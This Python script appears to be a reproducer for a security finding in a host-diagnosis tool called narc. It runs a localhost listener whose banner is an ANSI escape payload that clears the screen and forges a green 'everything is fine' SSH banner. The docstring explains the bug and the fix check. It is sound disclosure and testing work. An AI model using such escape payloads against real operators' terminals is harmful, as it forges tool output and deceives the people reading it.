#!/usr/bin/env python3
"""A listener whose banner is an escape sequence — the reproducer for finding ㉑.

narc renders a scanned host's banner into the operator's terminal, including
into `narc why`'s verdict line. Before the fix in internal/hostdetail/services.go
the bytes went through raw, so the host being diagnosed could clear the screen,
move the cursor, and forge a green "everything is fine" into narc's own output.

    # terminal 1
    docs/demo/evilbanner.py 2222

    # terminal 2 — cat -v renders ESC as ^[
    ./narc why 127.0.0.1:2222 | cat -v | grep answering

A pre-fix binary shows `^[[2J^[[H^[[1;32m...`; the fixed one shows `?[2J?[H...`
and emits no ESC bytes at all. See analysis.md §2.5.
"""

import socket
import sys

port = int(sys.argv[1]) if len(sys.argv) > 1 else 2222

# Clear screen, home the cursor, then a forged green banner and a blink attribute.
payload = b"\x1b[2J\x1b[H\x1b[1;32mSSH-2.0-TOTALLY_FINE\x1b[0m\x1b[5m"

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", port))
s.listen(8)
print(f"hostile banner listener on 127.0.0.1:{port} (ctrl-c to stop)", flush=True)

while True:
    try:
        conn, _ = s.accept()
    except KeyboardInterrupt:
        break
    except OSError:
        break
    conn.sendall(payload)
    conn.close()
